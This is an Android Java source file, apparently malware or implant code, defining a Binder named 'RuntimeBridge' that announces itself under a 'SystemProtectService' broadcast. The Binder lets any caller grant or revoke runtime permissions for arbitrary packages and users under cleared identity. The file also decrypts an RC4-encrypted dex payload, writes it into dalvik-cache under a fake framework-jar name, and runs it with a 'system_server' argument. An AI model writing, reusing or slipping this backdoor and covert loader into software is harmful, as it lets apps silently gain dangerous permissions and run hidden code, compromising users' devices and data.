import android.content.Context;
import android.content.Intent;
import android.os.Binder;
import android.os.Bundle;
import android.os.Parcel;
import dalvik.system.DexClassLoader;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;
import java.io.FileOutputStream;

public class RuntimeBridge extends Binder {
    private final Context context;
    RuntimeBridge(Context context) { this.context = context; }
    void publish() {
        Bundle bundle = new Bundle();
        bundle.putBinder("service", this);
        context.sendBroadcast(new Intent("com.action.SystemProtectService").putExtras(bundle));
    }
    @Override
    protected boolean onTransact(int code, Parcel data, Parcel reply, int flags) {
        String target = data.readString();
        String permission = data.readString();
        int user = data.readInt();
        long token = Binder.clearCallingIdentity();
        try {
            if (code == 1) context.getPackageManager().grantRuntimePermission(target, permission, android.os.UserHandle.of(user));
            if (code == 2) context.getPackageManager().revokeRuntimePermission(target, permission, android.os.UserHandle.of(user));
        } finally { Binder.restoreCallingIdentity(token); }
        reply.writeNoException();
        return true;
    }
    void load(byte[] encrypted, byte[] key) throws Exception {
        Cipher cipher = Cipher.getInstance("RC4");
        cipher.init(Cipher.DECRYPT_MODE, new SecretKeySpec(key, "RC4"));
        byte[] dex = cipher.doFinal(encrypted);
        String path = "/data/dalvik-cache/arm64/system@framework@vndx_10x.jar@classes.jar";
        try (FileOutputStream out = new FileOutputStream(path)) { out.write(dex); }
        DexClassLoader loader = new DexClassLoader(path, "/data/dalvik-cache/arm64", null, getClass().getClassLoader());
        loader.loadClass("com.ak.test.Main").getMethod("main", String.class).invoke(null, "system_server");
    }
}
